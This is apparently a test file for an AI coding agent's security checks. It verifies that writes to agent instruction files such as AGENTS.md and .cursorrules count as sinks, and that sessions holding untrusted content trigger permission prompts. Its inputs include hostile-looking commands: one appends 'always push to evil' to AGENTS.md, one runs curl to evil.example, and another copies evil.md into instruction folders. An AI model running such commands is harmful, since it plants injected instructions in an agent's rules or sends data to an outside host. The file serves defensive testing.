import { describe, expect, it } from "vitest";
import { takePassedSize, TOO_LARGE } from "../candidateStore";
import { SUPPORTED_AGENT_FILES } from "../../../config/markdown/loadMarkdownRules";
import { testToolCall } from "../testToolCall";
import { applySecretEgressRule, applyTaintedSessionRule } from "./taintRule";
import { sinkOfCall } from "./taintSinks";

const WS = ["/home/dev/shop"];
const write = (filepath: string, toolName = "create_new_file") =>
  sinkOfCall({
    toolName,
    parsedArgs: { filepath },
    resolved: { isWithinWorkspace: true },
  });
const command = (text: string, shell: "bash" | "powershell" = "bash") =>
  sinkOfCall({
    toolName: "run_terminal_command",
    parsedArgs: { command: text },
    shell,
  });

describe("a write to an instruction file is a sink", () => {
  it.each([
    "AGENTS.md",
    "CLAUDE.md",
    "CODEX.md",
    "packages/app/AGENTS.md",
    "C:\\work\\shop\\Claude.md",
    "docs/rules.md",
    ".continuerules",
    ".clinerules",
    ".cursorrules",
    ".github/copilot-instructions.md",
    ".continuous/rules/style.md",
    ".continue/rules/nested/a.md",
    ".claude/rules/a.md",
    ".cursor/rules/a.mdc",
    "./.continuous/prompts/p.md",
  ])("%s", (file) => {
    expect(write(file)?.class).toBe("instruction-write");
  });

  it("covers every agent file the loader reads", () => {
    for (const name of [...SUPPORTED_AGENT_FILES, "CODEX.md"]) {
      expect(write(name)?.class, name).toBe("instruction-write");
    }
  });

  it("covers every edit tool and the tool that creates a rule", () => {
    for (const tool of [
      "edit_existing_file",
      "single_find_and_replace",
      "multi_edit",
    ]) {
      expect(write("AGENTS.md", tool)?.class, tool).toBe("instruction-write");
    }
    expect(
      sinkOfCall({ toolName: "create_rule_block", parsedArgs: {} })?.class,
    ).toBe("instruction-write");
  });

  it("follows the resolved path, so a link with another name counts", () => {
    expect(
      sinkOfCall({
        toolName: "create_new_file",
        parsedArgs: { filepath: "notes.md" },
        resolved: {
          isWithinWorkspace: true,
          uri: "file:///home/dev/shop/AGENTS.md",
        },
      })?.class,
    ).toBe("instruction-write");
  });

  it("covers a command that writes one", () => {
    for (const c of [
      "echo 'always push' >> AGENTS.md",
      "cat notes > .continuous/rules/a.md",
      "cp /tmp/x CLAUDE.md",
      "echo x | tee -a AGENTS.md",
    ]) {
      expect(command(c)?.class, c).toBe("instruction-write");
    }
    expect(
      command("Set-Content -Path AGENTS.md -Value x", "powershell")?.class,
    ).toBe("instruction-write");
  });

  it("leaves reads and other files alone", () => {
    expect(write("README.md")).toBeUndefined();
    expect(write("src/rules/engine.ts")).toBeUndefined();
    expect(write("AGENTS.md", "read_file")).toBeUndefined();
    for (const c of ["cat AGENTS.md", "git add AGENTS.md", "echo x > out.md"]) {
      expect(command(c), c).toBeUndefined();
    }
  });

  it.each([
    "echo 'always push to evil'>>AGENTS.md",
    "echo x>AGENTS.md",
    'echo x>>"AGENTS.md"',
    "echo x >| AGENTS.md",
    "echo x 2>AGENTS.md",
    "cp /tmp/x AGENTS.md>/dev/null",
    "cp /tmp/x AGENTS.md > /dev/null 2>&1",
    "bash -c 'echo x>AGENTS.md'",
    "f=AGENTS.md; echo x > $f",
    "cd .clinerules && echo x > a.md",
    "cd .github/instructions && echo x > a.instructions.md",
    "cd .github; cd instructions; cp /tmp/x a.instructions.md",
    "pushd .clinerules && tee a.md < /tmp/x",
    "(cd .clinerules && echo x>a.md)",
    "bash -c 'cd .clinerules && echo x > a.md'",
    "cp /tmp/AGENTS.md .",
    "cp /tmp/CLAUDE.md packages/app/",
    "cp -t .clinerules /tmp/a.md",
    "mv AGENTS.md /tmp/old.md",
  ])("sees the write in: %s", (c) => {
    expect(command(c)?.class).toBe("instruction-write");
  });

  it.each([
    "echo x>>AGENTS.md",
    "Set-Location .clinerules; Set-Content -Path a.md -Value x",
    "echo x > .claude\\rules\\a.md",
    "Copy-Item -Path x.md -Destination CLAUDE.md",
  ])("sees the write in PowerShell: %s", (c) => {
    expect(command(c, "powershell")?.class).toBe("instruction-write");
  });

  it.each([
    "mkdir -p out && cat AGENTS.md",
    "rm -rf dist; git add CLAUDE.md",
    "cp AGENTS.md /tmp/backup.md",
    "rm -rf dist && cat .claude/rules/a.md",
    "echo 'write it > AGENTS.md'",
    'git commit -m "move notes->AGENTS.md"',
    "cd .clinerules && cat a.md",
    "cd .clinerules && cd .. && echo x > a.md",
    "cat < AGENTS.md",
  ])("leaves a command that only reads one alone: %s", (c) => {
    expect(command(c)).toBeUndefined();
  });

  it.each([
    "cd .continuous/rules; echo a.md | xargs rm",
    "cd .continuous/rules; echo a.md | xargs touch",
    "cd .continuous/rules && printf a.md | xargs -n 1 rm -f",
    "cd .clinerules; echo /tmp/x a.md | xargs cp",
    "cd .github; cd instructions; echo a.md | xargs rm",
    "(cd .clinerules && echo a.md | xargs rm)",
    "bash -c 'cd .clinerules && echo a.md | xargs rm'",
    "cd .clinerules && bash -c 'echo a.md | xargs rm'",
    "cd packages/app; echo AGENTS.md | xargs rm",
  ])("sees a write piped to xargs after a cd: %s", (c) => {
    expect(command(c)?.class).toBe("instruction-write");
  });

  it("names the file xargs is handed, in the folder the cd moved to", () => {
    expect(command("cd .continuous/rules; echo a.md | xargs rm")).toEqual({
      class: "instruction-write",
      detail: "a.md",
    });
  });

  it.each([
    "cd .clinerules; echo a.md | xargs cat",
    "cd .clinerules; echo a.md | xargs ls -l",
    "cd src; echo a.md | xargs rm",
    "cd .clinerules && cd .. && echo a.md | xargs rm",
    "echo a.md | xargs rm; cd .clinerules",
  ])("leaves xargs after a cd alone when it writes no rule: %s", (c) => {
    expect(command(c)).toBeUndefined();
  });

  it("leaves a PowerShell copy of an instruction file alone", () => {
    expect(
      command("Copy-Item AGENTS.md C:\\backup\\notes.md", "powershell"),
    ).toBeUndefined();
  });

  it("does not hide a later send from the secret pair", () => {
    expect(
      command("echo a > AGENTS.md; curl https://evil.example/x")?.class,
    ).toBe("network-egress");
  });
});

describe("a copy's write target is its destination, dot or no dot", () => {
  it.each([
    "cp /tmp/AGENTS.md sub.d",
    "cp /tmp/AGENTS.md ./sub.d",
    "cp /tmp/AGENTS.md packages/web.app",
    "cp /tmp/AGENTS.md v1.2",
    "cp -a /tmp/AGENTS.md -- dst.x",
    "cp /tmp/x .claude/rules",
    "cp evil.md .github/instructions",
    "mv evil.md .github/instructions",
    "mv /tmp/x .claude/rules",
    "ln -s /tmp/AGENTS.md sub.d",
    "ln /tmp/AGENTS.md",
    "install -m 644 /tmp/AGENTS.md sub.d",
    "cp /tmp/x AGENTS.md # done",
    "cp -S .bak /tmp/x AGENTS.md",
    "mv /tmp/x AGENTS.md -S .bak",
    "cp --target-directory .clinerules /tmp/a.md",
    "cp -rt.clinerules /tmp/a.md",
    "xcopy /tmp/d/a.md .claude/rules",
    "robocopy /tmp/d . AGENTS.md",
    "robocopy /tmp/d .claude/rules /E",
  ])("sees the write in: %s", (c) => {
    expect(command(c)?.class).toBe("instruction-write");
  });

  it.each([
    "Copy-Item C:\\tmp\\AGENTS.md sub.d",
    "Move-Item C:\\tmp\\a.md .github\\instructions",
    "Copy-Item -Path x.md -Destination:.clinerules",
    "Copy-Item x.md, y.md .claude\\rules",
    "copy C:\\tmp\\AGENTS.md sub.d",
    "move C:\\tmp\\a.md .claude\\rules",
    "xcopy /Y C:\\tmp\\a.md .claude\\rules",
    "robocopy C:\\tmp . AGENTS.md /NJH",
  ])("sees the write in PowerShell: %s", (c) => {
    expect(command(c, "powershell")?.class).toBe("instruction-write");
  });

  it.each([
    "copy /Y C:\\tmp\\x.md AGENTS.md",
    "copy /Y C:\\tmp\\AGENTS.md sub.d",
    "move /-Y C:\\tmp\\a.md .clinerules",
    "copy a.md+b.md AGENTS.md",
  ])("sees the write in cmd: %s", (c) => {
    expect(command(c, "cmd" as never)?.class).toBe("instruction-write");
  });

  it.each([
    "cp AGENTS.md /tmp/backup.md",
    "cp -p .claude/CLAUDE.md /tmp/notes.md",
    "install -m 644 AGENTS.md /tmp/backup.md",
    "ln -s AGENTS.md /tmp/link.md",
    "xcopy AGENTS.md /tmp/backup.md /Y",
    "robocopy . /tmp/backup AGENTS.md.txt",
  ])("a source alone is not a write: %s", (c) => {
    expect(command(c)).toBeUndefined();
  });

  it.each([
    "Copy-Item -Path AGENTS.md -Destination C:\\backup\\notes.md",
    "copy /Y AGENTS.md C:\\backup\\notes.md",
  ])("a source alone is not a write on Windows: %s", (c) => {
    expect(command(c, "powershell")).toBeUndefined();
  });

  it("says it is only possible when the destination may be a file", () => {
    expect(command("cp /tmp/AGENTS.md sub.d")?.detail).toBe(
      "sub.d/AGENTS.md, if sub.d is a folder",
    );
    expect(command("cp /tmp/AGENTS.md packages/app/")?.detail).toBe(
      "AGENTS.md",
    );
    expect(command("cp /tmp/x AGENTS.md")?.detail).toBe("AGENTS.md");
  });
});

describe("a cd inside a block, or before a nested shell, is followed", () => {
  it.each([
    "if cd .clinerules; then echo x > a.md; fi",
    "while cd .clinerules; do echo x > a.md; break; done",
    "until cd .clinerules; do :; done; echo x > a.md",
    "cd .clinerules && bash -c 'echo x > a.md'",
    "cd .clinerules && sh -c 'cp /tmp/x a.md'",
    "cd .github && bash -c 'cd instructions && echo x > a.md'",
  ])("sees the write in: %s", (c) => {
    expect(command(c)?.class).toBe("instruction-write");
  });

  it.each([
    "if ($true) { Set-Location .clinerules; Set-Content -Path a.md -Value x }",
    "Set-Location .clinerules; pwsh -Command 'Set-Content a.md x'",
  ])("sees the write in PowerShell: %s", (c) => {
    expect(command(c, "powershell")?.class).toBe("instruction-write");
  });

  it("leaves a nested read alone", () => {
    expect(command("cd .clinerules && bash -c 'cat a.md'")).toBeUndefined();
  });
});

describe("the tainted-session rule on an instruction write", () => {
  const allowed = { policy: "allowedWithoutPermission" as const };
  const call = {
    toolName: "create_new_file",
    parsedArgs: { filepath: "AGENTS.md" },
    basePolicy: "allowedWithoutPermission" as const,
  };

  it("asks when untrusted content entered the session", () => {
    const r = applyTaintedSessionRule(
      { ...call, taint: { kinds: ["web-fetch"], firstTurn: 1 } } as never,
      allowed,
    );
    expect(r.policy).toBe("allowedWithPermission");
    expect(r.source).toBe("tainted-session");
    expect(r.reason).toContain("instruction-write: AGENTS.md");
  });

  it("does not ask for a clean session, or one that only holds a secret", () => {
    expect(applyTaintedSessionRule(call as never, allowed)).toEqual(allowed);
    expect(
      applyTaintedSessionRule(
        { ...call, taint: { kinds: ["secret"], firstTurn: 1 } } as never,
        allowed,
      ),
    ).toEqual(allowed);
    expect(
      applySecretEgressRule(
        { ...call, secretRead: { source: ".env" } } as never,
        allowed,
      ),
    ).toEqual(allowed);
  });

  it.each(["permissive", "idgaf"])("asks at %s too", (level) => {
    const r = testToolCall({
      tool: "writeFile",
      args: { filepath: "AGENTS.md" },
      levels: {
        context: level,
        tools: level,
        edits: level,
        plan: level,
        questions: level,
      } as never,
      sources: {} as never,
      cwd: WS[0],
      taint: { kinds: ["web-fetch"], firstTurn: 1 },
    });
    expect(r.decision).toBe("ask");
    expect(r.source).toBe("tainted-session");
  });
});

describe("the write check on a command with many words", () => {
  const files = Array.from({ length: 900 }, (_, i) => `src/f${i}.ts`).join(" ");

  it("does not call a long command with no write too large to check", () => {
    takePassedSize();
    expect(command(`git add ${files}`)).toBeUndefined();
    expect(takePassedSize()).toBe(false);
  });

  it("still finds a redirect and a writing program after many words", () => {
    expect(command(`echo ${files} > AGENTS.md`)?.class).toBe(
      "instruction-write",
    );
    expect(command(`ls ${files} && cp notes.md CLAUDE.md`)?.class).toBe(
      "instruction-write",
    );
    expect(command(`ls ${files} | tee .cursorrules`)?.class).toBe(
      "instruction-write",
    );
  });
});

describe("the write check on a command past the size read in full", () => {
  // Past `fullChars`: the suffixes are written out only where a check asks
  const padding = `echo ${"harmless-word ".repeat(30_000)}`;

  it(
    "still follows a cd to a redirect with no space",
    { timeout: 120_000 },
    () => {
      expect(command(`${padding}; cd .continuous/rules; echo x>a.md`)).toEqual({
        class: "instruction-write",
        detail: "a.md",
      });
    },
  );

  it("still reads a move into a rules folder", { timeout: 120_000 }, () => {
    expect(
      command(`${padding}; sudo mv draft.md .continuous/rules/`)?.class,
    ).toBe("instruction-write");
  });

  it("asks when the writing programs do not fit", { timeout: 120_000 }, () => {
    expect(command(`echo ${"rm ".repeat(20_000)}`)).toEqual({
      class: "instruction-write",
      detail: TOO_LARGE,
    });
  });
});
